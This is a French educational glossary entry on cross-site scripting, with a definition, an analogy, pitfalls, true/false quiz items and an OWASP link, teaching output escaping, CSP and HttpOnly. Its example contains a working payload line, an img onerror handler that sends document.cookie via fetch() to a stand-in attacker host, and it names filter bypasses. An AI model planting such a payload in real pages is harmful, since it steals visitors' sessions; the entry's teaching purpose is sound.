---
mot: XSS
titre: XSS
niveau: 2
voir_aussi: [ECHAPPER, CSP, HTTPONLY, CSRF]
docs:
  - titre: OWASP – Cross Site Scripting Prevention Cheat Sheet
    url: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
defis:
  - affirmation: "Filtrer le mot « script » suffit à empêcher le XSS."
    reponse: faux
    explication: "`<img onerror=…>` ou `javascript:` passent sans lui : il faut échapper à l'affichage."
    phrase: "Filtrer le mot « script » : `<img onerror=…>` ou un lien `javascript:` passent sans lui."
  - affirmation: "Une faille XSS permet de voler la session d'un utilisateur."
    reponse: vrai
    explication: "Le script injecté agit dans la page, avec les droits de la victime."
    phrase: "Du JavaScript injecté s'exécute chez la victime."
---

## Définition

Le **XSS** (Cross-Site Scripting) consiste à faire **exécuter du JavaScript** dans la page d'un site, chez ses autres visiteurs, en passant par une donnée affichée **sans être échappée** : un commentaire, un pseudo, un paramètre d'URL. Le script agit avec les droits de la victime.

## Analogie

Un panneau d'affichage public où quelqu'un colle une fausse consigne « Donnez vos clés à l'accueil » : les passants la croient officielle.

## En pratique

```html
<!-- Le commentaire d'un visiteur, affiché tel quel : -->
<p class="avis">Super livre ! <img src="x" onerror="fetch('https://pirate.exemple/?c=' + document.cookie)"></p>
<!-- Échappé, il s'afficherait comme du texte : &lt;img src=&quot;x&quot; …&gt; -->
```

## Pièges courants

- Filtrer le mot « script » : `<img onerror=…>` ou un lien `javascript:` passent sans lui.
- Échapper à l'enregistrement au lieu de l'affichage : la même donnée sert dans plusieurs contextes (HTML, JSON, URL).

## À retenir

- Du JavaScript injecté s'exécute chez la victime.
- Parade : échapper à l'affichage, selon le contexte.
- CSP et HttpOnly limitent les dégâts.
